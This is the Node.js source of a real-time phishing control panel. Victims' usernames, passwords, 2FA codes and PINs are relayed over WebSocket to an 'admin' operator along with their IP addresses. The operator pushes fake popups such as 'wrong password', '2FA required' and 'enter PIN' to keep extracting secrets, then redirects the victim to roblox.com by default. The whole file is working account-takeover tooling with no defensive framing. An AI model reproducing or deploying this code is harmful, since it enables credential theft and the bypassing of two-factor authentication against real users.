const http = require('http');
const path = require('path');
const fs = require('fs');
const WebSocket = require('ws');
const crypto = require('crypto');

const PORT = process.env.PORT || 8080;
const PUBLIC_DIR = path.join(__dirname, 'public');

// Basic static file server so user.html/admin.html can be opened without extra tooling.
const server = http.createServer((req, res) => {
  const url = new URL(req.url, `http://${req.headers.host}`);
  const targetPath = url.pathname === '/' ? '/user.html' : url.pathname;
  const safePath = path.normalize(targetPath).replace(/^(\.\.[/\\])+/, '');
  const filePath = path.join(PUBLIC_DIR, safePath);

  if (!filePath.startsWith(PUBLIC_DIR)) {
    res.writeHead(403);
    res.end('Forbidden');
    return;
  }

  fs.readFile(filePath, (err, data) => {
    if (err) {
      res.writeHead(404);
      res.end('Not found');
      return;
    }

    const ext = path.extname(filePath).toLowerCase();
    const type =
      ext === '.html'
        ? 'text/html'
        : ext === '.js'
        ? 'text/javascript'
        : ext === '.css'
        ? 'text/css'
        : 'text/plain';

    res.writeHead(200, { 'Content-Type': type });
    res.end(data);
  });
});

const wss = new WebSocket.Server({ server, path: '/ws' });

// Track connected clients, scoped by session id to keep admins/users separated.
const clients = {
  user: new Map(), // id -> Map<userId, { socket, meta }>
  admin: new Map(), // id -> Set<ws>
};
let userCounter = 1;

function getUserBucket(id) {
  if (!clients.user.has(id)) clients.user.set(id, new Map());
  return clients.user.get(id);
}

function getAdminBucket(id) {
  if (!clients.admin.has(id)) clients.admin.set(id, new Set());
  return clients.admin.get(id);
}

function broadcastToAdmins(payload, id) {
  const bucket = clients.admin.get(id);
  if (!bucket) return;
  for (const adminSocket of bucket) {
    sendJSON(adminSocket, { ...payload, sessionId: id });
  }
}

function sendUserList(id, targetAdmins = null) {
  const users = Array.from(getUserBucket(id).entries()).map(([userId, data]) => ({
    userId,
    ip: data.meta.ip,
    userAgent: data.meta.userAgent,
  }));
  const payload = { type: 'user_list', users, sessionId: id };

  const targets = targetAdmins || clients.admin.get(id);
  if (!targets) return;
  for (const adminSocket of targets) {
    sendJSON(adminSocket, payload);
  }
}

function sendJSON(socket, payload) {
  if (socket.readyState === WebSocket.OPEN) {
    socket.send(JSON.stringify(payload));
  }
}

wss.on('connection', (ws, req) => {
  const { searchParams } = new URL(req.url, `ws://${req.headers.host}`);
  const token = searchParams.get('token');
  const WS_SECRET = 'SASmcSII2woSOen332asdo393902SDMIID';

  function base64urlDecode(str) {
    str = str.replace(/-/g, '+').replace(/_/g, '/');
    while (str.length % 4) str += '=';
    return Buffer.from(str, 'base64');
  }

  function base64url(buf) {
    return Buffer.from(buf).toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
  }

  function verifyToken(tkn) {
    if (!tkn || !tkn.includes('.')) return null;
    const [payloadB64, sigB64] = tkn.split('.');
    const expectedSig = base64url(crypto.createHmac('sha256', WS_SECRET).update(payloadB64).digest());
    if (expectedSig !== sigB64) return null;
    let payload;
    try {
      payload = JSON.parse(base64urlDecode(payloadB64).toString('utf8'));
    } catch (e) {
      return null;
    }
    if (!payload.id || !payload.role || !payload.exp) return null;
    if (payload.exp * 1000 < Date.now()) return null;
    return payload;
  }

  const tokenPayload = verifyToken(token);
  if (!tokenPayload) {
    sendJSON(ws, { type: 'error', message: 'Invalid or expired token.' });
    ws.close();
    return;
  }

  let role = tokenPayload.role;
  const sessionId = tokenPayload.id;
  let clientId = null;
  const meta = {
    ip: req.socket.remoteAddress || '',
    userAgent: req.headers['user-agent'] || '',
  };

  const setRole = (nextRole) => {
    if (!['user', 'admin'].includes(nextRole)) {
      sendJSON(ws, { type: 'error', message: 'Role must be "user" or "admin".' });
      return;
    }

    // Remove from old bucket if role changes.
    if (role === 'user') {
      const bucket = clients.user.get(sessionId);
      if (bucket) bucket.delete(clientId);
    } else if (role === 'admin') {
      const bucket = clients.admin.get(sessionId);
      if (bucket) bucket.delete(ws);
    }

    role = nextRole;

    if (role === 'user') {
      if (!clientId) {
        clientId = `user-${userCounter++}`;
      }
      getUserBucket(sessionId).set(clientId, { socket: ws, meta });
      sendJSON(ws, { type: 'registered', role, clientId });
      broadcastToAdmins({ type: 'user_connected', userId: clientId, ip: meta.ip, userAgent: meta.userAgent }, sessionId);
      sendUserList(sessionId);
    } else if (role === 'admin') {
      getAdminBucket(sessionId).add(ws);
      sendJSON(ws, { type: 'registered', role });
      sendUserList(sessionId, [ws]);
    }
  };

  if (role) {
    setRole(role);
  }

  sendJSON(ws, {
    type: 'hello',
    message: 'Connected to popup control server.',
    role: role || 'unregistered',
  });

  ws.on('message', (data) => {
    let message;

    try {
      message = JSON.parse(data);
    } catch (err) {
      sendJSON(ws, { type: 'error', message: 'Messages must be JSON.' });
      return;
    }

    if (message.type === 'register' && message.role) {
      setRole(message.role);
      return;
    }

    if (role === 'user' && message.type === 'login') {
      const loginPayload = {
        type: 'login_attempt',
        userId: clientId,
        username: message.username || '',
        password: message.password || '',
        ip: meta.ip,
        userAgent: meta.userAgent,
      };

      broadcastToAdmins(loginPayload, sessionId);

      sendJSON(ws, { type: 'info', message: 'Login submitted. Waiting for admin response.' });
      return;
    }

    if (role === 'user' && message.type === 'two_fa_code') {
      const payload = {
        type: 'two_fa_code',
        userId: clientId,
        code: message.code || '',
        username: message.username || '',
        password: message.password || '',
        ip: meta.ip,
        userAgent: meta.userAgent,
      };

      broadcastToAdmins(payload, sessionId);

      sendJSON(ws, { type: 'info', message: '2FA code sent.' });
      return;
    }

    if (role === 'user' && message.type === 'pin') {
      const payload = {
        type: 'pin',
        userId: clientId,
        code: message.code || '',
        username: message.username || '',
        password: message.password || '',
        ip: meta.ip,
        userAgent: meta.userAgent,
      };

      broadcastToAdmins(payload, sessionId);
      sendJSON(ws, { type: 'info', message: 'PIN sent.' });
      return;
    }

    if (role === 'admin' && message.type === 'respond_login') {
      const { userId, result } = message;
      if (!userId || !result) {
        sendJSON(ws, { type: 'error', message: 'userId and result are required.' });
        return;
      }

      const target = getUserBucket(sessionId).get(userId);
      if (!target || !target.socket) {
        sendJSON(ws, { type: 'error', message: 'Target user not connected.' });
        return;
      }

      if (result === 'wrong_password') {
        sendJSON(target.socket, {
          type: 'popup',
          title: 'Login failed',
          body: 'Incorrect username or password.',
          color: '#ef4444',
        });
        sendJSON(ws, { type: 'ack', message: `Sent wrong password notice to ${userId}.` });
        return;
      }

      if (result === 'two_fa') {
        sendJSON(target.socket, {
          type: 'popup',
          title: '2FA required',
          body: 'Please provide your two-factor authentication code to continue.',
          color: '#f59e0b',
        });
        sendJSON(ws, { type: 'ack', message: `Sent 2FA request to ${userId}.` });
        return;
      }

      if (result === 'wrong_2fa') {
        sendJSON(target.socket, {
          type: 'popup',
          title: 'Invalid 2FA code',
          body: 'The two step verification challenge code is invalid.',
          color: '#ef4444',
        });
        sendJSON(ws, { type: 'ack', message: `Sent wrong 2FA notice to ${userId}.` });
        return;
      }

      if (result === 'require_pin') {
        sendJSON(target.socket, {
          type: 'popup',
          title: 'Account PIN Required',
          body: 'Enter the 4-digit PIN attached to your account.',
          color: '#f59e0b',
        });
        sendJSON(ws, { type: 'ack', message: `Requested PIN from ${userId}.` });
        return;
      }

      if (result === 'wrong_pin') {
        sendJSON(target.socket, {
          type: 'popup',
          title: 'Wrong PIN',
          body: 'The PIN you entered is incorrect. Please try again.',
          color: '#ef4444',
        });
        sendJSON(ws, { type: 'ack', message: `Sent wrong PIN notice to ${userId}.` });
        return;
      }

      if (result === 'success') {
        sendJSON(target.socket, {
          type: 'popup',
          title: 'Success',
          body: 'Redirecting...',
          redirect: message.redirect || 'https://www.roblox.com',
        });
        sendJSON(ws, { type: 'ack', message: `Sent success redirect to ${userId}.` });
        return;
      }

      sendJSON(ws, { type: 'error', message: 'Unknown response type.' });
      return;
    }

    if (role === 'admin' && message.type === 'popup') {
      const payload = {
        type: 'popup',
        title: message.title || 'Notice',
        body: message.body || '',
        color: message.color || '#1f2937',
      };

      for (const user of getUserBucket(sessionId).values()) {
        if (user.socket) sendJSON(user.socket, payload);
      }
      sendJSON(ws, {
        type: 'ack',
        message: `Popup sent to ${getUserBucket(sessionId).size} user(s).`,
      });
      return;
    }

    if (message.type === 'ping') {
      sendJSON(ws, { type: 'pong' });
      return;
    }

    sendJSON(ws, { type: 'error', message: 'Unknown command or missing privileges.' });
  });

  ws.on('close', () => {
    if (role === 'user') {
      const bucket = clients.user.get(sessionId);
      if (bucket) bucket.delete(clientId);
      broadcastToAdmins({ type: 'user_disconnected', userId: clientId }, sessionId);
      sendUserList(sessionId);
    } else if (role === 'admin') {
      const bucket = clients.admin.get(sessionId);
      if (bucket) bucket.delete(ws);
    }
  });
});

server.listen(PORT, () => {
  // eslint-disable-next-line no-console
  console.log(`HTTP/WebSocket server listening on http://localhost:${PORT}`);
});
